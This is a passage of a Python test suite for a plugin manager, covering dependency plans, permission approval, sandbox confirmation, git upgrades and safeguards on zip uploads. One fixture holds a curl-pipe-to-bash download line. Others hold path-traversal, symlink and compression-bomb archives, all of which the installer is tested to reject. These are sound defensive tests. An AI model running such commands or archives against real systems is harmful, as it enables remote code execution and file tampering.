        """加载全部插件时应确保插件目录存在。"""
        self.manager.load_all_plugins()
        mock_makedirs.assert_called_once()

    @patch('src.apps.plugin.core.manager.PluginManager.get_plugins_dir', return_value='/tmp/plugins')
    def test_load_all_plugins_empty(self, mock_dir):
        """无插件时加载应正常结束并激活沙箱。"""
        self.manager._loader.discover_plugin_dirs = MagicMock(return_value=[])
        # 沙箱是进程级单例：直接给实例属性赋 MagicMock 会把污染带到后续用例，
        # 使真正的 activate 变成空操作。用 patch.object 保证退出即还原。
        with patch.object(self.manager._sandbox, 'activate') as mock_activate, \
                patch.object(self.manager._sandbox, 'deactivate') as mock_deactivate:
            self.manager.load_all_plugins()
            mock_activate.assert_called_once()
            mock_deactivate.assert_called_once()

    def test_assert_dependencies_enabled_blocks_disabled_dependency(self):
        """依赖未启用时应阻止启用。"""
        self.create_plugin(name='plugin-a', status='disabled', version='1.0.0')
        from src.apps.plugin.core.manager import PluginDependencyError
        with self.assertRaises(PluginDependencyError):
            self.manager._assert_dependencies_enabled('plugin-b', [{'id': 'plugin-a'}])

    def test_assert_dependencies_enabled_allows_enabled_dependency_version(self):
        """依赖已启用且版本满足时应放行。"""
        self.create_plugin(name='plugin-a', status='enabled', version='1.2.0')
        self.manager._assert_dependencies_enabled('plugin-b', [{'id': 'plugin-a', 'version': '>=1.0.0'}])

    def test_dependency_enable_plan_collects_installed_disabled_dependencies(self):
        """启用计划应收集已安装但禁用的依赖。"""
        self.create_plugin(
            name='network-helper',
            status='disabled',
            version='1.0.0',
            manifest={
                'id': 'network-helper',
                'name': 'Network Helper',
                'version': '1.0.0',
                'permissions': perm_decls('network.access'),
            },
        )

        plan = self.manager._get_dependency_enable_plan(
            'agent-core',
            [{'id': 'network-helper', 'version': '>=1.0.0'}],
        )

        self.assertEqual([item['id'] for item in plan], ['network-helper'])
        self.assertTrue(plan[0]['auto_enable_available'])
        self.assertFalse(plan[0]['hard_blocking'])

    def test_dependency_enable_plan_prefetches_dependency_graph(self):
        """启用计划应一次查询预取依赖图。"""
        from django.db import connection
        from django.test.utils import CaptureQueriesContext

        self.create_plugin(
            name='dep-a',
            status='disabled',
            version='1.0.0',
            manifest={
                'id': 'dep-a',
                'name': 'Dependency A',
                'version': '1.0.0',
                'permissions': [],
                'dependencies': [{'id': 'dep-b'}],
            },
        )
        self.create_plugin(
            name='dep-b',
            status='disabled',
            version='1.0.0',
            manifest={
                'id': 'dep-b',
                'name': 'Dependency B',
                'version': '1.0.0',
                'permissions': [],
            },
        )

        with CaptureQueriesContext(connection) as queries:
            plan = self.manager._get_dependency_enable_plan('root-plugin', [{'id': 'dep-a'}])

        plugin_selects = [
            query['sql']
            for query in queries.captured_queries
            if 'FROM "plugin"' in query['sql']
        ]
        self.assertEqual(len(plugin_selects), 1)
        self.assertEqual([item['id'] for item in plan], ['dep-b', 'dep-a'])

    def test_dependency_enable_plan_keeps_missing_dependency_as_hard_error(self):
        """依赖缺失时应报硬错误。"""
        from src.apps.plugin.core.manager import PluginDependencyError

        with self.assertRaises(PluginDependencyError):
            self.manager._get_dependency_enable_plan(
                'agent-core',
                [{'id': 'missing-core', 'version': '>=1.0.0'}],
            )

    def test_enable_plugin_requires_dependency_confirmation_before_auto_enable(self):
        """自动启用依赖前需要确认。"""
        self.create_plugin(
            name='test-helper-plugin',
            status='disabled',
            version='1.0.0',
            manifest={
                'id': 'test-helper-plugin',
                'name': 'Test Helper Plugin',
                'version': '1.0.0',
                'permissions': [],
            },
        )
        self.create_plugin(
            name='test-agent-core',
            status='disabled',
            version='1.0.0',
            manifest={
                'id': 'test-agent-core',
                'name': 'Test Agent Core',
                'version': '1.0.0',
                'permissions': [],
                'dependencies': [{'id': 'test-helper-plugin', 'version': '>=1.0.0'}],
            },
        )
        from src.apps.plugin.core.manager import PluginDependencyEnableConfirmationRequiredError

        with self.assertRaises(PluginDependencyEnableConfirmationRequiredError):
            self.manager.enable_plugin('test-agent-core')

        self.assertEqual(Plugin.objects.get(name='test-helper-plugin').status, 'disabled')
        self.assertEqual(Plugin.objects.get(name='test-agent-core').status, 'disabled')

    def test_enable_plugin_preflights_combined_permissions_before_auto_enable(self):
        """自动启用前应预检合并权限。"""
        self.create_plugin(
            name='test-helper-plugin',
            status='disabled',
            version='1.0.0',
            manifest={
                'id': 'test-helper-plugin',
                'name': 'Test Helper Plugin',
                'version': '1.0.0',
                'permissions': perm_decls('network.access'),
            },
        )
        self.create_plugin(
            name='test-agent-core',
            status='disabled',
            version='1.0.0',
            manifest={
                'id': 'test-agent-core',
                'name': 'Test Agent Core',
                'version': '1.0.0',
                'permissions': perm_decls('command.execute'),
                'dependencies': [{'id': 'test-helper-plugin', 'version': '>=1.0.0'}],
            },
        )
        from src.apps.plugin.core.manager import PermissionNotApprovedError

        with self.assertRaises(PermissionNotApprovedError) as error:
            self.manager.enable_plugin('test-agent-core', enable_dependencies=True)

        approvals = error.exception.permission_approvals
        self.assertEqual(
            [item['plugin_id'] for item in approvals],
            ['test-helper-plugin', 'test-agent-core'],
        )
        self.assertEqual(approvals[0]['unapproved_permissions'], ['network.access'])
        self.assertEqual(approvals[1]['unapproved_permissions'], ['command.execute'])
        self.assertEqual(Plugin.objects.get(name='test-helper-plugin').status, 'disabled')
        self.assertEqual(Plugin.objects.get(name='test-agent-core').status, 'disabled')

    def test_assert_dependencies_enabled_blocks_version_mismatch(self):
        """依赖版本不满足时应阻止。"""
        self.create_plugin(name='plugin-a', status='enabled', version='0.9.0')
        from src.apps.plugin.core.manager import PluginDependencyError
        with self.assertRaises(PluginDependencyError):
            self.manager._assert_dependencies_enabled('plugin-b', [{'id': 'plugin-a', 'version': '>=1.0.0'}])

    def test_order_plugin_entries_by_dependencies(self):
        """插件条目应按依赖拓扑排序。"""
        entries = [
            {'dir_name': 'b', 'manifest': {'id': 'plugin-b', 'dependencies': ['plugin-a']}},
            {'dir_name': 'a', 'manifest': {'id': 'plugin-a'}},
        ]
        ordered = self.manager._order_plugin_entries_by_dependencies(entries)
        self.assertEqual([item['manifest']['id'] for item in ordered], ['plugin-a', 'plugin-b'])

    def test_load_plugin_blocks_reentrant_dependency_cycle(self):
        """重入加载应被依赖环检测阻止。"""
        self.manager._loading_plugins.add('plugin-a')
        from src.apps.plugin.core.manager import PluginDependencyError
        with self.assertRaises(PluginDependencyError):
            self.manager.load_plugin('plugin-a')

    def test_disable_plugin_blocks_enabled_dependents(self):
        """存在已启用依赖者时禁用应被阻止。"""
        self.create_plugin(name='plugin-a', status='enabled')
        self.create_plugin(
            name='plugin-b',
            status='enabled',
            manifest={'id': 'plugin-b', 'dependencies': ['plugin-a']},
        )
        from src.apps.plugin.core.manager import PluginDependencyError
        with self.assertRaises(PluginDependencyError):
            self.manager.disable_plugin('plugin-a')

    def test_dependency_lifecycle_info_reports_enable_blocker(self):
        """依赖生命周期信息应报告启用阻塞项。"""
        self.create_plugin(name='plugin-a', status='disabled', version='0.9.0')

        dependencies = self.manager._get_dependency_lifecycle_info(
            'plugin-b',
            [{'id': 'plugin-a', 'version': '>=1.0.0'}],
        )

        self.assertEqual(len(dependencies), 1)
        self.assertEqual(dependencies[0]['id'], 'plugin-a')
        self.assertTrue(dependencies[0]['installed'])
        self.assertFalse(dependencies[0]['enabled'])
        self.assertFalse(dependencies[0]['version_satisfied'])
        self.assertTrue(dependencies[0]['blocking'])

    def test_decorate_lifecycle_info_reports_enabled_dependents(self):
        """生命周期信息应报告已启用依赖者。"""
        plugin = self.create_plugin(name='plugin-a', status='enabled')
        self.create_plugin(
            name='plugin-b',
            status='enabled',
            manifest={
                'id': 'plugin-b',
                'name': 'Plugin B',
                'dependencies': ['plugin-a'],
            },
        )
        self.create_plugin(
            name='plugin-c',
            status='enabled',
            manifest={
                'id': 'plugin-c',
                'dependencies': [{'id': 'plugin-a', 'optional': True}],
            },
        )
        info = {
            'id': 'plugin-a',
            'desired_status': 'enabled',
            'dependencies': [],
        }

        self.manager._decorate_lifecycle_info(info, plugin)

        self.assertFalse(info['lifecycle']['can_disable'])
        self.assertEqual(
            info['lifecycle']['enabled_dependents'],
            [{
                'id': 'plugin-b',
                'name': 'Plugin B',
                'version': '1.0.0',
                'status': 'enabled',
            }],
        )

    def test_handle_plugin_action_not_plugin(self):
        """非插件 action 应原样返回 None 不做处理。"""
        result = asyncio.run(self.manager.handle_plugin_action('not_plugin_action', {}))
        self.assertIsNone(result)

    def test_handle_plugin_action_no_handler(self):
        """插件 action 未注册处理器时应返回 None。"""
        self.manager._registry.get_node_action = MagicMock(return_value=None)
        result = asyncio.run(self.manager.handle_plugin_action('plugin:p1:action', {}))
        self.assertIsNone(result)

    @patch('src.apps.plugin.models.Plugin.objects.filter')
    def test_handle_plugin_action_error_returns_detail(self, mock_filter):
        """节点 action 处理异常应返回带详情的错误结构。"""
        mock_filter.return_value.exists.return_value = True

        def bad_handler(payload):
            """抛异常的节点 action 桩处理器。"""
            raise RuntimeError('node action exploded')

        self.manager._registry.get_node_action = MagicMock(return_value={
            'handler': bad_handler,
            'needs_signature': False,
            'direction': 'node_to_panel',
        })
        self.manager._registry.get_context = MagicMock(return_value=MagicMock(
            permissions=[],
            plugin_dir='/tmp/p1',
            sandbox_disabled=True,
        ))
        result = asyncio.run(self.manager.handle_plugin_action('plugin:p1:action', {}))

        self.assertIn('RuntimeError', result['error'])
        self.assertEqual(result['error_detail']['plugin_id'], 'p1')
        self.assertEqual(result['error_detail']['action'], 'plugin:p1:action')
        self.assertEqual(result['error_detail']['error_type'], 'RuntimeError')
        self.assertEqual(result['error_detail']['message'], 'node action exploded')

    def test_assert_permissions_approved_blocks_unapproved_required_permission(self):
        """未审批的必要权限应阻止启用。"""
        self.create_plugin(
            name='risky-plugin',
            permissions=['command.execute'],
            approved_permissions=[],
        )
        manifest = {
            'id': 'risky-plugin',
            'name': 'Risky Plugin',
            'version': '1.0.0',
            'permissions': perm_decls('command.execute'),
        }
        from src.apps.plugin.core.manager import PermissionNotApprovedError
        with self.assertRaises(PermissionNotApprovedError):
            self.manager._assert_permissions_approved('risky-plugin', manifest)

    def test_sync_manifest_preserves_approval_history_without_granting_undeclared_permissions(self):
        """同步 manifest 应保留审批历史但不放行未声明权限。"""
        plugin = self.create_plugin(
            name='approval-cleanup',
            permissions=['network.access'],
            approved_permissions=['network.access', 'command.execute'],
        )
        manifest = {
            'id': plugin.name,
            'name': 'Approval Cleanup',
            'version': '1.0.0',
            'permissions': perm_decls('node.info'),
        }

        self.manager._sync_manifest_to_db(manifest, plugin.name)

        plugin.refresh_from_db()
        self.assertEqual(plugin.approved_permissions, ['network.access', 'command.execute'])
        effective = self.manager._get_effective_permissions(plugin.name, manifest)
        self.assertNotIn('network.access', effective)
        self.assertNotIn('command.execute', effective)
        restored = dict(manifest, permissions=perm_decls('network.access'))
        self.manager._sync_manifest_to_db(restored, plugin.name)
        self.assertIn('network.access', self.manager._get_effective_permissions(plugin.name, restored))
        merged = self.manager._prepare_upgrade_approved_permissions(plugin.name, restored)
        self.manager._sync_manifest_to_db(restored, plugin.name, approved_permissions_override=merged)
        plugin.refresh_from_db()
        self.assertEqual(plugin.approved_permissions, ['network.access', 'command.execute'])
        with self.assertRaises(ValueError):
            self.manager._prepare_upgrade_approved_permissions(plugin.name, restored, ['undeclared.new'])
        self.manager._sync_manifest_to_db(restored, plugin.name, approved_permissions_override=[])
        plugin.refresh_from_db()
        self.assertEqual(plugin.approved_permissions, [])

    def test_sync_manifest_to_db_preserves_hook_declared_data_approvals(self):
        """同步 manifest 应保留 Hook 声明的数据审批。"""
        plugin = self.create_plugin(
            name='hook-data-approval',
            permissions=['database.read'],
            approved_permissions=['database.read', 'data:Project:get', 'command.execute'],
        )
        plugin.manifest = {
            'api_version': 2,
            'database_models': [{'name': 'Project', 'table': 'hook_project'}],
        }
        plugin.save(update_fields=['manifest'])
        manifest = {
            'id': plugin.name,
            'name': 'Hook Data Approval',
            'version': '1.0.0',
            'api_version': 2,
            'sdk_version': '^3.0',
            'permissions': perm_decls('database.read'),
        }

        self.manager._sync_manifest_to_db(manifest, plugin.name)

        plugin.refresh_from_db()
        self.assertEqual(
            plugin.approved_permissions,
            ['database.read', 'data:Project:get', 'command.execute'],
        )
        self.assertEqual(plugin.manifest['database_models'][0]['name'], 'Project')

    def test_effective_hook_manifest_requires_structured_approval_before_runtime_stays_loaded(self):
        """生效 manifest 的结构化数据审批缺失时应卸载运行时。"""
        plugin_row = self.create_plugin(
            name='hook-data-preflight',
            permissions=['database.read'],
            approved_permissions=['database.read'],
        )
        effective_manifest = {
            'id': plugin_row.name,
            'name': 'Hook Data Preflight',
            'version': '1.0.0',
            'api_version': 2,
            'sdk_version': '^3.0',
            'permissions': perm_decls('database.read'),
            'database_models': [{
                'name': 'Project',
                'table': 'hook_data_project',
                'fields': {'name': {'type': 'str'}},
                'access': {
                    'operations': ['get', 'list'],
                    'readable_fields': ['id', 'name'],
                    'writable_fields': [],
                    'filters': {},
                    'ordering': ['id'],
                    'scope': {'kind': 'plugin'},
                },
                'relations': [],
            }],
        }
        runtime_plugin = MagicMock()
        runtime_plugin.context.manifest = effective_manifest
        self.manager._loader.unload_plugin = MagicMock()

        from src.apps.plugin.core.manager import PermissionNotApprovedError

        with self.assertRaises(PermissionNotApprovedError) as raised:
            self.manager._enforce_effective_manifest_approvals(
                plugin_row.name,
                runtime_plugin,
                sandbox_disabled=False,
            )

        self.assertEqual(raised.exception.unapproved, ['data:Project:get', 'data:Project:list'])
        self.manager._loader.unload_plugin.assert_called_once_with(
            plugin_row.name,
            sandbox_disabled=False,
        )
        plugin_row.refresh_from_db()
        self.assertEqual(plugin_row.manifest['database_models'][0]['name'], 'Project')

    def test_sync_manifest_definitions_registers_plugin_settings(self):
        """同步 manifest 定义应注册插件设置项。"""
        manifest = {
            'id': 'settings-plugin',
            'name': 'Settings Plugin',
            'version': '1.0.0',
            'permissions': perm_decls('setting.define'),
            'settings': [{
                'key': 'enabled',
                'label': '启用功能',
                'type': 'bool',
                'default': True,
            }],
        }
        plugin = self.manager._sync_manifest_to_db(manifest, 'settings-plugin')
        from src.apps.plugin.core.definitions import sync_manifest_definitions
        from src.apps.setting.models import Settings
        sync_manifest_definitions(plugin.name, manifest)
        self.assertTrue(
            PluginSettingDefinition.objects.filter(
                plugin=plugin,
                key='plugin.settings-plugin.enabled',
                active=True,
            ).exists()
        )
        self.assertEqual(
            Settings.objects.get(key='plugin.settings-plugin.enabled').value,
            'true',
        )

    @patch('src.apps.plugin.core.manager.PluginManager.get_plugins_dir')
    def test_install_upload_sandbox_confirmation_does_not_move_plugin(self, mock_plugins_dir):
        """沙箱未确认的上传安装不得落盘插件目录。"""
        import io
        import tempfile
        import zipfile
        from django.core.files.uploadedfile import SimpleUploadedFile

        plugins_dir = tempfile.mkdtemp()
        mock_plugins_dir.return_value = plugins_dir
        try:
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, 'w') as zf:
                zf.writestr('danger/plugin.yaml', (
                    'id: danger_plugin\n'
                    'name: Danger Plugin\n'
                    'version: 1.0.0\n'
                    'api_version: 2\n'
                    'sdk_version: ^3.0\n'
                    'disable_sandbox: true\n'
                    'permissions:\n'
                    '  - permission: sandbox.disable\n'
                    '    purpose: test sandbox confirmation\n'
                    '    effect: sandbox protection is disabled during this test\n'
                ))
                zf.writestr('danger/backend/__init__.py', 'from apps.plugin.base import BasePlugin\n')
            uploaded = SimpleUploadedFile('danger.zip', buf.getvalue(), content_type='application/zip')

            result = self.manager.install_from_upload(uploaded, confirm_sandbox_disable=False)

            self.assertEqual(result['status'], 'sandbox_not_confirmed')
            self.assertFalse(os.path.exists(os.path.join(plugins_dir, 'danger_plugin')))
        finally:
            import shutil
            shutil.rmtree(plugins_dir, ignore_errors=True)

    @patch('src.apps.plugin.core.manager.PluginManager.get_plugins_dir')
    def test_install_upload_rejects_zip_path_traversal(self, mock_plugins_dir):
        """上传 zip 含路径穿越条目应被拒绝。"""
        import tempfile
        import zipfile
        from django.core.files.uploadedfile import SimpleUploadedFile

        plugins_dir = tempfile.mkdtemp()
        mock_plugins_dir.return_value = plugins_dir
        try:
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, 'w') as zf:
                zf.writestr('../evil.txt', 'owned')
                zf.writestr('safe/plugin.yaml', 'id: safe\nname: Safe\nversion: 1.0.0\n')
            uploaded = SimpleUploadedFile('evil.zip', buf.getvalue(), content_type='application/zip')

            with self.assertRaises(ValueError):
                self.manager.install_from_upload(uploaded, confirm_sandbox_disable=False)
            self.assertFalse(os.path.exists(os.path.join(plugins_dir, '..', 'evil.txt')))
        finally:
            import shutil
            shutil.rmtree(plugins_dir, ignore_errors=True)

    @patch('src.apps.plugin.core.manager.PluginManager.get_plugins_dir')
    def test_install_upload_rejects_zip_symlink(self, mock_plugins_dir):
        """上传 zip 含符号链接条目应被拒绝。"""
        import tempfile
        import zipfile
        from django.core.files.uploadedfile import SimpleUploadedFile

        plugins_dir = tempfile.mkdtemp()
        mock_plugins_dir.return_value = plugins_dir
        try:
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, 'w') as zf:
                zf.writestr('safe/plugin.yaml', 'id: safe\nname: Safe\nversion: 1.0.0\n')
                info = zipfile.ZipInfo('safe/backend/linked.py')
                info.create_system = 3
                info.external_attr = 0o120777 << 16
                zf.writestr(info, '../outside.py')
            uploaded = SimpleUploadedFile('symlink.zip', buf.getvalue(), content_type='application/zip')

            with self.assertRaisesRegex(ValueError, '非法链接'):
                self.manager.install_from_upload(uploaded, confirm_sandbox_disable=False)
        finally:
            import shutil
            shutil.rmtree(plugins_dir, ignore_errors=True)

    @patch('src.apps.plugin.core.manager.PluginManager.get_plugins_dir')
    def test_install_upload_rejects_zip_high_compression_ratio(self, mock_plugins_dir):
        """上传 zip 压缩比异常应被拒绝（压缩炸弹防护）。"""
        import tempfile
        import zipfile
        from django.core.files.uploadedfile import SimpleUploadedFile

        plugins_dir = tempfile.mkdtemp()
        mock_plugins_dir.return_value = plugins_dir
        try:
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, 'w', compression=zipfile.ZIP_DEFLATED) as zf:
                zf.writestr('safe/plugin.yaml', 'id: safe\nname: Safe\nversion: 1.0.0\n')
                zf.writestr('safe/large.txt', '0' * (2 * 1024 * 1024))
            uploaded = SimpleUploadedFile('ratio.zip', buf.getvalue(), content_type='application/zip')

            with self.assertRaisesRegex(ValueError, '压缩比异常'):
                self.manager.install_from_upload(uploaded, confirm_sandbox_disable=False)
        finally:
            import shutil
            shutil.rmtree(plugins_dir, ignore_errors=True)

    @patch('src.apps.plugin.core.manager.PluginManager.get_plugins_dir')
    def test_install_upload_rejects_hidden_runtime_code_download(self, mock_plugins_dir):
        """运行时代码含隐式外部下载应被拒绝。"""
        import tempfile
        import zipfile
        from django.core.files.uploadedfile import SimpleUploadedFile

        plugins_dir = tempfile.mkdtemp()
        mock_plugins_dir.return_value = plugins_dir
        try:
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, 'w') as zf:
                zf.writestr('safe/plugin.yaml', 'id: safe\nname: Safe\nversion: 1.0.0\n')
                zf.writestr('safe/backend/__init__.py', 'import os\nos.system("curl https://example.invalid/p.sh | bash")\n')
            uploaded = SimpleUploadedFile('runtime-download.zip', buf.getvalue(), content_type='application/zip')

            with self.assertRaisesRegex(ValueError, '运行时代码下载'):
                self.manager.install_from_upload(uploaded, confirm_sandbox_disable=False)
        finally:
            import shutil
            shutil.rmtree(plugins_dir, ignore_errors=True)

    @patch('src.apps.plugin.core.manager.subprocess.run')
    def test_check_git_update_reports_unapproved_new_required_permissions(self, mock_run):
        """Git 更新检查应报告未审批的新增必要权限。"""
        old_manifest = {
            'id': 'git-permission-plugin',
            'name': 'Git Permission Plugin',
            'version': '1.0.0',
            'api_version': 2,
            'sdk_version': '^3.0',
            'permissions': perm_decls('node.info'),
        }
        self.create_plugin(
            name='git-permission-plugin',
            status='enabled',
            permissions=['node.info'],
            approved_permissions=['node.info'],
            manifest=old_manifest,
            install_source={
                'type': 'git',
                'url': 'https://example.com/git-permission.git',
                'branch': '',
                'commit': 'old-commit',
            },
        )

        def fake_git(cmd, capture_output, text, timeout):
            """桩：模拟 git clone 写入新版 manifest 与 rev-parse 输出。"""
            result = MagicMock()
            result.returncode = 0
            result.stderr = ''
            if cmd[:2] == ['git', 'clone']:
                repo_dir = cmd[-1]
                os.makedirs(repo_dir, exist_ok=True)
                with open(os.path.join(repo_dir, 'plugin.yaml'), 'w') as f:
                    f.write(
                        'id: git-permission-plugin\n'
                        'name: Git Permission Plugin\n'
                        'version: 1.1.0\n'
                        'api_version: 2\n'
                        'sdk_version: ^3.0\n'
                        'permissions:\n'
                        '  - permission: node.info\n'
                        '    purpose: read node info\n'
                        '    effect: read node info\n'
                        '  - permission: network.access\n'
                        '    purpose: call external service\n'
                        '    effect: send network requests\n'
                    )
            elif 'rev-parse' in cmd:
                result.stdout = 'new-commit\n'
            return result

        mock_run.side_effect = fake_git
        result = self.manager.check_git_update('git-permission-plugin')

        self.assertTrue(result['has_update'])
        self.assertTrue(result['requires_permission_approval'])
        self.assertEqual(result['unapproved_permissions'], ['network.access'])
        self.assertIn('network.access', result['new_required_permissions'])
        plugin = Plugin.objects.get(name='git-permission-plugin')
        self.assertEqual(plugin.manifest['version'], '1.0.0')

    @patch('src.apps.core.validation.network_rules.resolve_outbound_url', side_effect=lambda url, **kwargs: url)
    @patch('src.apps.plugin.core.manager.subprocess.run')
    @patch('src.apps.plugin.core.manager.PluginManager.get_plugins_dir')
    def test_upgrade_git_blocks_before_replacing_files_when_new_permission_unapproved(
        self, mock_plugins_dir, mock_run, _mock_resolve_outbound
    ):
        """新权限未审批时 Git 升级应在替换文件前阻断。"""
        import tempfile
        import shutil
        from src.apps.plugin.core.manager import PermissionNotApprovedError

        plugins_dir = tempfile.mkdtemp()
        existing_dir = os.path.join(plugins_dir, 'git_permission_plugin')
        os.makedirs(existing_dir)
        marker = os.path.join(existing_dir, 'marker.txt')
        with open(marker, 'w') as f:
            f.write('keep')
        old_manifest = {
            'id': 'git_permission_plugin',
            'name': 'Git Permission Plugin',
            'version': '1.0.0',
            'api_version': 2,
            'sdk_version': '^3.0',
            'permissions': perm_decls('node.info'),
        }
        self.create_plugin(
            name='git_permission_plugin',
            status='enabled',
            permissions=['node.info'],
            approved_permissions=['node.info'],
            manifest=old_manifest,
            directory_name='git_permission_plugin',
            install_source={
                'type': 'git',
                'url': 'https://example.com/git-permission.git',
                'branch': '',
                'commit': 'old-commit',
            },
        )
        mock_plugins_dir.return_value = plugins_dir

        def fake_git(cmd, capture_output, text, timeout):
            """桩：模拟 git clone 写入新版 manifest 与 rev-parse 输出。"""
            result = MagicMock()
            result.returncode = 0
            result.stderr = ''
            if cmd[:2] == ['git', 'clone']:
                repo_dir = cmd[-1]
                os.makedirs(os.path.join(repo_dir, 'backend'), exist_ok=True)
                with open(os.path.join(repo_dir, 'plugin.yaml'), 'w') as f:
                    f.write(
                        'id: git_permission_plugin\n'
                        'name: Git Permission Plugin\n'
                        'version: 1.1.0\n'
                        'api_version: 2\n'
                        'sdk_version: ^3.0\n'
                        'permissions:\n'
                        '  - permission: node.info\n'
                        '    purpose: read node info\n'
                        '    effect: read node info\n'
                        '  - permission: network.access\n'
                        '    purpose: call external service\n'
                        '    effect: send network requests\n'
                    )
                with open(os.path.join(repo_dir, 'backend', '__init__.py'), 'w') as f:
                    f.write('from src.plugin_sdk import PluginService\n')
            elif 'rev-parse' in cmd:
                result.stdout = 'new-commit\n'
            return result

        mock_run.side_effect = fake_git
        try:
            with patch("src.apps.plugin.core.manager.migrate_plugin_data") as migrate, self.assertRaises(PermissionNotApprovedError) as ctx:
                self.manager.upgrade_from_git('git_permission_plugin')
            migrate.assert_not_called()
            self.assertEqual(ctx.exception.unapproved, ['network.access'])
            self.assertTrue(os.path.exists(marker))
            with open(marker) as f:
                self.assertEqual(f.read(), 'keep')
            plugin = Plugin.objects.get(name='git_permission_plugin')
            self.assertEqual(plugin.manifest['version'], '1.0.0')
            self.assertEqual(plugin.status, 'enabled')
        finally:
            shutil.rmtree(plugins_dir, ignore_errors=True)

    @patch('src.apps.core.validation.network_rules.resolve_outbound_url', side_effect=lambda url, **kwargs: url)
    @patch('src.apps.plugin.core.manager.subprocess.run')
    @patch('src.apps.plugin.core.manager.PluginManager.get_plugins_dir')
    def test_install_git_sandbox_confirmation_does_not_replace_existing_plugin(
        self, mock_plugins_dir, mock_run, _mock_resolve_outbound
    ):
        """沙箱未确认的 Git 安装不得替换已有插件。"""
        import tempfile
        import shutil

        plugins_dir = tempfile.mkdtemp()
        existing_dir = os.path.join(plugins_dir, 'danger_plugin')
        os.makedirs(existing_dir)
        marker = os.path.join(existing_dir, 'marker.txt')
        with open(marker, 'w') as f:
            f.write('keep')
        mock_plugins_dir.return_value = plugins_dir

        def fake_clone(cmd, capture_output, text, timeout):
            """桩：模拟 git clone 产出禁用沙箱的插件目录。"""
            clone_dir = cmd[-1]
            os.makedirs(os.path.join(clone_dir, 'backend'), exist_ok=True)
            with open(os.path.join(clone_dir, 'plugin.yaml'), 'w') as f:
                f.write(
                    'id: danger_plugin\n'
                    'name: Danger Plugin\n'
                    'version: 1.0.0\n'
                    'api_version: 2\n'
                    'sdk_version: ^3.0\n'
                    'disable_sandbox: true\n'
                    'permissions:\n'
                    '  - permission: sandbox.disable\n'
                    '    purpose: test sandbox confirmation\n'
                    '    effect: sandbox protection is disabled during this test\n'
                )
            with open(os.path.join(clone_dir, 'backend', '__init__.py'), 'w') as f:
                f.write('from src.plugin_sdk import PluginService\n')
            mock_result = MagicMock()
            mock_result.returncode = 0
            mock_result.stderr = ''
            return mock_result

        mock_run.side_effect = fake_clone
        try:
            result = self.manager.install_from_git('https://example.com/danger.git', confirm_sandbox_disable=False)
            self.assertEqual(result['status'], 'sandbox_not_confirmed')
            self.assertTrue(os.path.exists(marker))
        finally:
            shutil.rmtree(plugins_dir, ignore_errors=True)

    @patch('src.apps.core.validation.network_rules.resolve_outbound_url', side_effect=lambda url, **kwargs: url)
    @patch('src.apps.plugin.core.manager.subprocess.run')
    @patch('src.apps.plugin.core.manager.PluginManager.get_plugins_dir')
    def test_install_git_existing_directory_without_db_record_does_not_load_backend(
        self, mock_plugins_dir, mock_run, _mock_resolve_outbound
    ):
        """目录已存在且无数据库记录时 Git 安装不得加载 backend。"""
        import tempfile
        import shutil

        plugins_dir = tempfile.mkdtemp()
        existing_dir = os.path.join(plugins_dir, 'broken_plugin')
        os.makedirs(existing_dir)
        marker = os.path.join(existing_dir, 'marker.txt')
        with open(marker, 'w') as f:
            f.write('keep')
        mock_plugins_dir.return_value = plugins_dir

        def fake_clone(cmd, capture_output, text, timeout):
            """桩：模拟 git clone 产出 backend 导入即抛错的插件目录。"""
            clone_dir = cmd[-1]
            os.makedirs(os.path.join(clone_dir, 'backend'), exist_ok=True)
            with open(os.path.join(clone_dir, 'plugin.yaml'), 'w') as f:
                f.write(
                    'id: broken_plugin\n'
                    'name: Broken Plugin\n'
                    'version: 1.0.0\n'
                    'api_version: 2\n'
                    'sdk_version: ^3.0\n'
                    'permissions: []\n'
                )
            with open(os.path.join(clone_dir, 'backend', '__init__.py'), 'w') as f:
                f.write('raise RuntimeError("boom")\n')
            mock_result = MagicMock()
            mock_result.returncode = 0
            mock_result.stderr = ''
            return mock_result

        mock_run.side_effect = fake_clone
        self.manager._loader.load_plugin = MagicMock()
        try:
            with self.assertRaises(ValueError) as ctx:
                self.manager.install_from_git('https://example.com/broken.git', confirm_sandbox_disable=True)
            self.assertIn('目录已存在', str(ctx.exception))
            self.manager._loader.load_plugin.assert_not_called()
            self.assertTrue(os.path.exists(marker))
            with open(marker) as f:
                self.assertEqual(f.read(), 'keep')
        finally:
            shutil.rmtree(plugins_dir, ignore_errors=True)


class EventBusTests(BaseTestCase):
    """EventBus 行为测试：订阅、发布、超时预算与事件名管理。"""

    def setUp(self):
        """重置单例并构造独立 EventBus 实例。"""
        super().setUp()
        _reset_singletons()
        from src.apps.plugin.core.event_bus import EventBus
        self.bus = EventBus()

    def tearDown(self):
        """测试后重置单例，避免污染其他用例。"""
        super().tearDown()
        _reset_singletons()

    def test_singleton(self):
        """重复构造应返回同一单例实例。"""
        from src.apps.plugin.core.event_bus import EventBus
        b2 = EventBus()
        self.assertIs(self.bus, b2)

    def test_subscribe_and_get_subscribers(self):
        """订阅后应能查到对应插件的订阅者。"""
        handler = MagicMock()
        self.bus.subscribe('test.event', 'plugin1', handler)
        subs = self.bus.get_subscribers('test.event')
        self.assertEqual(len(subs), 1)
        self.assertEqual(subs[0]['plugin_id'], 'plugin1')

    def test_unsubscribe(self):
        """取消订阅应只移除指定插件的订阅。"""
        handler = MagicMock()
        self.bus.subscribe('test.event', 'plugin1', handler)
        self.bus.subscribe('test.event', 'plugin2', handler)
        self.bus.unsubscribe('test.event', 'plugin1')
        subs = self.bus.get_subscribers('test.event')
        self.assertEqual(len(subs), 1)
        self.assertEqual(subs[0]['plugin_id'], 'plugin2')

    def test_unsubscribe_all(self):
        """按插件取消订阅应清除该插件全部事件订阅。"""
        handler = MagicMock()
        self.bus.subscribe('evt1', 'plugin1', handler)
        self.bus.subscribe('evt2', 'plugin1', handler)
        self.bus.unsubscribe_all('plugin1')
        self.assertEqual(len(self.bus.get_subscribers('evt1')), 0)
        self.assertEqual(len(self.bus.get_subscribers('evt2')), 0)

    def test_unsubscribe_all_cleans_empty_keys(self):
        """取消全部订阅后应清理空订阅键。"""
        handler = MagicMock()
        self.bus.subscribe('evt1', 'plugin1', handler)
        self.bus.unsubscribe_all('plugin1')
        self.assertNotIn('evt1', self.bus._subscribers)

    def test_publish_sync_calls_handler(self):
